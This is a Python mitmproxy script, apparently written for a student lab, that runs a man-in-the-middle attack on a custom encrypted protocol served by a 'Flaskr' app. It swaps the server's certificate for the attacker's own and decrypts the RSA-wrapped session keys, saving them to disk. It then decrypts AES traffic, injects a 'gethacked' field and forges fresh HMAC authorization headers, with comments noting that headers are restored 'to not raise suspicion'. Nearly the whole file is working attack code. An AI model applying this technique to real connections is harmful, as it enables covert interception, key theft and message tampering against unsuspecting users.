from mitmproxy import http

import sys
import OpenSSL
import json

sys.path.append("..")  # Adds higher directory to python modules path. (Do not use .. in import)
from encryption import utils, aes, salsa, sha1, rsa, key_exchange, mac


def request(flow: http.HTTPFlow) -> None:
    """
    steps hacking session:
        1) Get public key                                                               (client -> student)
        2) Pass get request to Flaskr                                                   (student -> flaskr)
        3) Public key in get response                                                   (flaskr -> student)
        4) Student swaps the public key with it's own request                           (student -> client)
        5) Encrypted message RSA                                                        (client -> student)
        |
        | Decrypted, aangepast + opslaan session key
        v
        6) re-encrypted message (w/ server key) sent to Flaskr RSA                      (student -> flaskr)
        7) Server ack met session key (HMAC)                                            (flaskr -> student)
        8) Send by traffic with HMAC                                                    (student -> client)
    """

    file = open('output.txt', 'a')
    file.write("\n----------Request begin----------")

    url_lastSlash = flow.request.url.rsplit('/', 1)[1]

    if 'client_hello' == url_lastSlash:
        file.write("\n----------step 1----------")
        file.write("\n----------step 2----------")
        pass
    elif 'client_ack' == url_lastSlash:

        file.write("\n----------client ack in request----------")

        contentEncoding = ""
        content = b''
        i = 0
        for pos, (key, value) in enumerate(flow.request.headers.items()):
            if key == 'Content-Encoding':
                contentEncoding = flow.request.headers['Content-Encoding']
                flow.request.headers['Content-Encoding'] = ''  # remove custom encoding, otherwise can't handle
                content = flow.request.content  # = our ciphertext
                i = pos
                break

        encrypt = flow.request.headers['Encryption']
        nonce = getValue('salt', encrypt)

        "5) Encrypted message RSA "
        if contentEncoding == 'rsa-oaep':

            file.write("\n----------step 5----------")

            plaintext = rsa.decrypt(content, 'setup/student_pri', nonce).decode()
            encryption_key = plaintext[:100] # encryption key for aes
            auth_key = plaintext[100:] # authorization key for hmac

            # keys wegschrijven naar json file:
            d = {"encr_key": encryption_key, "auth_key": auth_key}
            writeJson("keys/keys.json", d)

            file.write("\n----------step 6----------")

            "6) re-encrypted message (w/ server key) sent to Flaskr RSA"
            ciphertext_public_flaskr = rsa.encrypt(plaintext.encode(), 'keys/server_pu', nonce)
            flow.request.content = ciphertext_public_flaskr

        # put the 'Content-Encoding' header back in the same position (to not raise suspicion)
        if 'Content-Encoding' in flow.request.headers:
            flow.request.headers['Content-Encoding'] = contentEncoding
        else:
            flow.request.headers.insert(i, 'Content-Encoding', contentEncoding)

    elif flow.request.method == "POST":

        encoding = ""
        content = b''
        i = 0
        for pos, (key, value) in enumerate(flow.request.headers.items()):
            if key == 'Content-Encoding':
                encoding = flow.request.headers['Content-Encoding']
                flow.request.headers['Content-Encoding'] = ''  # remove custom encoding, otherwise can't handle
                content = flow.request.content  # = our ciphertext
                i = pos
                break

        change = True

        encrypt = flow.request.headers['Encryption']
        nonce = getValue('salt', encrypt)

        # Get session info
        session_info = readJson('keys/session_info.json')
        encr_key = session_info['encr_key']
        auth_key = session_info['auth_key']

        decrypted = aes.decrypt(content, encr_key, nonce)

        if change: # set change var to True to change content

            changed_content = decrypted.decode() + "&" + "text" + "=" + "gethacked"

            encrypted = aes.encrypt(changed_content.encode(), encr_key, nonce)

            flow.request.content = encrypted

            # put the 'Content-Encoding' header back in the same position (to not raise suspicion)
            if 'Content-Encoding' in flow.request.headers:
                flow.request.headers['Content-Encoding'] = encoding
            else:
                flow.request.headers.insert(i, 'Content-Encoding', encoding)

            # need to authorize
            StringToAuth = makeStringToAuth(flow, encrypted)
            auth = flow.request.headers['Authorization']
            auth_info = getAuthorizationInformation(auth)
            nonce = str(auth_info['nonce'][0])

            _mac = mac.generate_mac_hmac(StringToAuth[0].encode(), auth_key, nonce)  # hexstring

            algorithm_name = "hmac"
            HeaderNames = StringToAuth[1]
            Authorization = algorithm_name + " " + \
                            "keyid=" + "\"" + str(session_info['session_id']) + "\"" + "," + \
                            "nonce=" + "\"" + str(nonce) + "\"" + "," + \
                            "headers=" + "\"" + HeaderNames + "\"" + "," + \
                            "mac=" + "\"" + str(_mac) + "\""

            flow.request.headers["Authorization"] = Authorization
            flow.request.headers['X-Authorization-Timestamp'] = str(int(flow.request.timestamp_end))

        else:
            # put the 'Content-Encoding' header back in the same position (to not raise suspicion)
            if 'Content-Encoding' in flow.request.headers:
                flow.request.headers['Content-Encoding'] = encoding
            else:
                flow.request.headers.insert(i, 'Content-Encoding', encoding)

    file.write("\n----------Request end----------")
    file.close()


def response(flow: http.HTTPFlow) -> None:
    # Example: Change the title of the page
    # flow.response.content = flow.response.content.decode().replace("Flaskr", "Flaskr-Spoofed").encode()
    # TODO: Hack away

    file = open('output.txt', 'a')
    file.write("\n----------Response begin----------")

    url_lastSlash = flow.request.url.rsplit('/', 1)[1]
    if 'client_hello' == url_lastSlash: # server sends public key in get response

        file.write("\n----------step 3----------")

        "3) Public key in get response (flaskr -> student)"
        server_cert = flow.response.content
        open('keys/server.crt', 'wb').write(server_cert)
        getPublicKey('keys/server.crt', 'keys/server_pu.pem')

        file.write("\n----------step 4----------")
        file.write("\n----------swap public key----------")

        "4) Student swaps the public key with it's own request (student -> client)"
        with open('setup/student.crt', "rb") as f:
            flow.response.content = f.read()

    elif 'client_ack' == url_lastSlash:

        file.write("\n----------step 7----------")

        "7) Server ack met session key (HMAC)"

        contentEncoding = ""
        content = b''
        i = 0
        for pos, (key, value) in enumerate(flow.response.headers.items()):
            if key == 'Content-Encoding':
                contentEncoding = flow.response.headers['Content-Encoding']
                flow.response.headers['Content-Encoding'] = ''  # remove custom encoding, otherwise can't handle
                content = flow.response.content  # = our ciphertext
                i = pos
                break

        encrypt = flow.response.headers['Encryption']
        nonce = getValue('salt', encrypt)

        keys_dict = readJson("keys/keys.json")
        encr_key = keys_dict["encr_key"]
        auth_key = keys_dict["auth_key"]

        decrypted = aes.decrypt(content, encr_key, nonce[:16])

        session_id = int(decrypted[:5].decode())
        session_end = float(decrypted[5:].decode())

        # session wegschrijven naar json file:
        d = {"encr_key": encr_key, "auth_key": auth_key, "session_id": session_id, "session_end": session_end}
        writeJson("keys/session_info.json", d)

        flow.response.content = aes.encrypt(decrypted, encr_key, nonce[:16])

        "8) Send by traffic with HMAC "

        # put the 'Content-Encoding' header back in the same position (to not raise suspicion)
        if 'Content-Encoding' in flow.request.headers:
            flow.response.headers['Content-Encoding'] = contentEncoding
        else:
            flow.response.headers.insert(i, 'Content-Encoding', contentEncoding)


    file.write("\n----------Response End----------")
    file.close()

def writeJson(path, dict):
    """
    write to json file.
    :param path: path to json file
    :param dict: dictionary
    :return:
    """
    with open(path, "w") as f:
        json.dump(dict, f)

def readJson(path):
    """
    read json file.
    :param path: path to json file
    :return: dictionary
    """
    with open(path, "r") as json_file:
        return json.load(json_file)

def getPublicKey(checked_crt: str, public_key_output_path: str):
    with open(checked_crt, "rb") as f:
        checked = OpenSSL.crypto.load_certificate(OpenSSL.crypto.FILETYPE_PEM, f.read())
    public_key = checked.get_pubkey()
    with open(public_key_output_path, "wb") as f:
        f.write(OpenSSL.crypto.dump_publickey(OpenSSL.crypto.FILETYPE_PEM, public_key))

def makeStringToAuth(flow: http.HTTPFlow, plaintext):
    """
    Function for stringToAuth from our project code.
    :param flow: flow
    :param plaintext: ciphertext in this case (encrypt-then-authenticate)
    :return: (StringToAuth, HeaderNames)
    """
    HeaderNames = ""
    Headers = ""

    headersList = [(header, headerValue) for header, headerValue in flow.request.headers.items() if str(header) != 'Authorization' and str(header) != 'X-Authorization-Timestamp']
    headersList = sorted(headersList, key=lambda tup: tup[0])

    for header, headerValue in headersList:
        HeaderNames += header + "; "  # HTTP-Header-Name [ + ";" + HTTP-Header-Name, for all headers in HTTP message]
        Headers += header.lower() + ": " + headerValue.lower() + '\n'  # ... [ + "\n" + Lowercase( HTTP-Header-Name ) + ":" + HTTP-Header-Value, for all headers in HTTP message]

    Headers = Headers[:len(Headers) - 1] if len(Headers) != 0 else Headers

    StringToAuth = flow.request.method + "\n" + \
                   flow.request.headers['Host'] + "\n" + \
                   flow.request.path + "\n" + \
                   Headers + \
                   "\n" + str(plaintext)
    return StringToAuth, HeaderNames


def getValue(key, encrypt):
    """
    Finds the value (str) of variable key (str) in the string encrypt.
    Used for getting values out of headervalues that consist of (key, value)-elements inside one very long string.
    """
    start = encrypt.find(key) + len(key) + 2
    value = ''
    for i in range(start, len(encrypt)):
        if encrypt[i] != '\"':
            value += encrypt[i]
        else:
            return value

def getAuthorizationInformation(auth: str) -> dict[str, list]:
    """
    Splits the authorization information in pieces and place this in a dictionary
    :param auth: the authorization information
    :return: dictionary of separated information
    """

    auth_info = {}
    key, value = '', ''
    b_key = True
    count = 0
    isHeader = False
    for chr in auth:

        if chr == '\"':
            count += 1

        if count % 2 == 0:
            b_key = False
            isHeader = False

        if chr == ';':
            if key not in auth_info:
                auth_info[key] = []
            auth_info[key].append(value)
            value = ''
            isHeader = True

        elif (chr == ' ' or chr == ',') and not isHeader:
            if len(auth_info) == 0:
                auth_info['algorithm'] = [value]
                value = ''
                key = ''
                continue

            elif key not in auth_info:
                auth_info[key] = []
            if value != ' ':
                auth_info[key].append(value)
            value = ''
            key = ''

        elif chr == '=':
            b_key = True

        else:
            if chr != '\"':
                if b_key or len(auth_info) == 0:
                    value += chr
                else:
                    key += chr

    auth_info[key] = [value]

    return auth_info